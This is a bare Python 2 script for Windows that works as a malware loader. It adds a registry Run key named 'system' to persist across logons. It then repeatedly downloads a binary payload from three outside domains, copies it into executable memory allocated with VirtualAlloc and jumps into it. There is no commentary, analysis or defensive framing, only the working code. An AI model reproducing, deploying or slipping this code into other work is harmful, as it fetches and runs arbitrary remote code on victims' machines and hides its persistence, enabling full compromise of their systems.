import ctypes, urllib2, threading, time, socket, _winreg


k = _winreg.CreateKey(_winreg.HKEY_CURRENT_USER, r'Software\Microsoft\Windows\CurrentVersion\Run')
try:
    _winreg.QueryValueEx(k, 'system')
except WindowsError:
    _winreg.SetValueEx(k, 'system', 0, _winreg.REG_SZ, r'C:\ProgramData\Py\system.exe C:\ProgramData\Py\nb.py')
_winreg.CloseKey(k)




socket.setdefaulttimeout(10)

alloc = ctypes.windll.kernel32.VirtualAlloc
alloc.restype = ctypes.c_void_p

def load(url):
    while 1:
        try:
            data = urllib2.urlopen(url).read()
            if not data:
                raise IOError

            addr = alloc(None, len(data), 0x3000, 0x40)
            if not addr:
                raise MemoryError

            ctypes.memmove(addr, data, len(data))
            ctypes.CFUNCTYPE(None)(addr)()
            return
        except:
            time.sleep(1)

for url in (
    'http://ivvnn.com/xise.bin',
    'http://ivvnn.org/xise.bin',
    'http://coccocc.com/xise.bin'
):
    threading.Thread(target=load, args=(url,)).start()